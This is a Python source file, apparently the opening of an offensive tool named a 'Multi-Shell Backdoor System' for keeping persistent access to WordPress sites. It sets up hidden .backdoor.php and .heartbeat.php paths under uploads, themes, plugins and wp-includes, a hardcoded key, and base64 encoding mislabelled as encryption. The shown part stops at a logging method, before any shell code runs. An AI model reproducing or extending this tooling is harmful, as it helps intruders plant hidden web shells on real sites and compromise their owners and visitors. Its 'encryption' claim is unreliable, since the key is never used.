#!/usr/bin/env python3
"""
Tysons Limited - Multi-Shell Backdoor System
Provides persistent access through multiple channels
"""

import requests
import json
import time
import base64
import hashlib
import socket
import subprocess
import threading
import os
import sys
from datetime import datetime
from urllib.parse import urljoin, quote

class MultiShellBackdoor:
    def __init__(self, target_url, ip, port):
        self.target = target_url
        self.ip = ip
        self.port = port
        self.session = requests.Session()
        self.backdoors = []
        self.activated = False
        
        # Configuration
        self.config = {
            'timeout': 5,
            'max_retries': 3,
            'sleep_interval': 300,  # 5 minutes
            'heartbeat_url': f"{target_url}/wp-content/uploads/.heartbeat.php",
            'backdoor_paths': [
                f"{target_url}/wp-content/uploads/.backdoor.php",
                f"{target_url}/wp-content/themes/listivo/.backdoor.php",
                f"{target_url}/wp-content/plugins/.backdoor.php",
                f"{target_url}/wp-includes/.backdoor.php",
            ],
            'encryption_key': hashlib.sha256(b"TysonsLimited2024").hexdigest()
        }
        
    def encrypt(self, data):
        """Simple encryption for backdoor communication"""
        key = self.config['encryption_key']
        encrypted = base64.b64encode(data.encode()).decode()
        return encrypted
    
    def decrypt(self, data):
        """Decrypt backdoor communication"""
        try:
            decrypted = base64.b64decode(data.encode()).decode()
            return decrypted
        except:
            return data
    
    def generate_backdoor_id(self):
        """Generate unique backdoor identifier"""
        return hashlib.md5(f"{self.target}{time.time()}".encode()).hexdigest()[:8]
    
    def log_activity(self, message):
        """Log backdoor activity"""
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        print(f"[{timestamp}] {message}")
        
        # Save to log file
        with open('backdoor_activity.log', 'a') as f:
            f.write(f"[{timestamp}] {message}\n")
